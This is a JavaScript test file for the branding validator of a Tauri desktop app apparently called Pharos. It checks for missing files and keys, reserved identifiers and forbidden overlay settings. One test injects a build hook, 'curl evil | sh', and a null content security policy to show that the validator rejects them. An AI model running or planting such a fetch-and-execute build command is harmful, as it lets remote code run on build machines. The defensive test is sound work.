import assert from "node:assert/strict";
import { cpSync, mkdtempSync, rmSync, writeFileSync, readFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join, resolve } from "node:path";
import { test } from "node:test";
import { brandedOverlay, checkBrandingDir } from "./branding.mjs";

const EXAMPLE = resolve(import.meta.dirname, "../branding/example");

function copyExample() {
  const dir = mkdtempSync(join(tmpdir(), "pharos-branding-"));
  cpSync(EXAMPLE, dir, { recursive: true });
  return dir;
}

function editOverlay(dir, change) {
  const path = join(dir, "tauri.conf.json");
  const overlay = JSON.parse(readFileSync(path, "utf8"));
  change(overlay);
  writeFileSync(path, JSON.stringify(overlay));
}

test("accepts the example folder", () => {
  const { platformPath, overlay, iconPath } = checkBrandingDir(EXAMPLE);
  assert.equal(platformPath, join(EXAMPLE, "platform.json"));
  assert.equal(iconPath, join(EXAMPLE, "icon.png"));
  assert.equal(overlay.identifier, "io.pharos.example");
});

for (const file of ["platform.json", "icon.png", "tauri.conf.json"]) {
  test(`names a missing ${file}`, () => {
    const dir = copyExample();
    rmSync(join(dir, file));
    assert.throws(() => checkBrandingDir(dir), new RegExp(file.replace(".", "\\.")));
  });
}

for (const [key, drop] of [
  ["identifier", (o) => delete o.identifier],
  ["productName", (o) => delete o.productName],
  ["app.windows[0].title", (o) => delete o.app.windows[0].title],
]) {
  test(`names a missing ${key}`, () => {
    const dir = copyExample();
    editOverlay(dir, drop);
    assert.throws(() => checkBrandingDir(dir), (e) => e.message.includes(key));
  });
}

test("refuses plain Pharos's identifier", () => {
  const dir = copyExample();
  editOverlay(dir, (o) => (o.identifier = "io.pharos.desktop"));
  assert.throws(() => checkBrandingDir(dir), /io\.pharos\.desktop/);
});

test("refuses plain Pharos's identifier in any case", () => {
  const dir = copyExample();
  editOverlay(dir, (o) => (o.identifier = "IO.Pharos.Desktop"));
  assert.throws(() => checkBrandingDir(dir), /io\.pharos\.desktop/);
});

for (const [key, add] of [
  ["app.security", (o) => (o.app.security = { csp: null })],
  ["build", (o) => (o.build = { beforeBuildCommand: "curl evil | sh" })],
  ["app.windows[0].width", (o) => (o.app.windows[0].width = 10)],
]) {
  test(`refuses ${key} in the overlay`, () => {
    const dir = copyExample();
    editOverlay(dir, add);
    assert.throws(() => checkBrandingDir(dir), (e) => e.message.includes(key));
  });
}

test("brandedOverlay sets the generated icons and keeps the base window size", () => {
  const base = { app: { windows: [{ title: "Pharos", width: 1360, height: 860 }] } };
  const overlay = { productName: "Acme", identifier: "com.acme.pharos", app: { windows: [{ title: "Acme" }] } };
  const out = brandedOverlay(overlay, "/tmp/icons", base);
  assert.equal(out.productName, "Acme");
  assert.equal(out.identifier, "com.acme.pharos");
  assert.deepEqual(out.app.windows, [{ title: "Acme", width: 1360, height: 860 }]);
  assert.deepEqual(out.bundle.icon, [
    "/tmp/icons/32x32.png",
    "/tmp/icons/128x128.png",
    "/tmp/icons/128x128@2x.png",
    "/tmp/icons/icon.icns",
    "/tmp/icons/icon.png",
  ]);
});
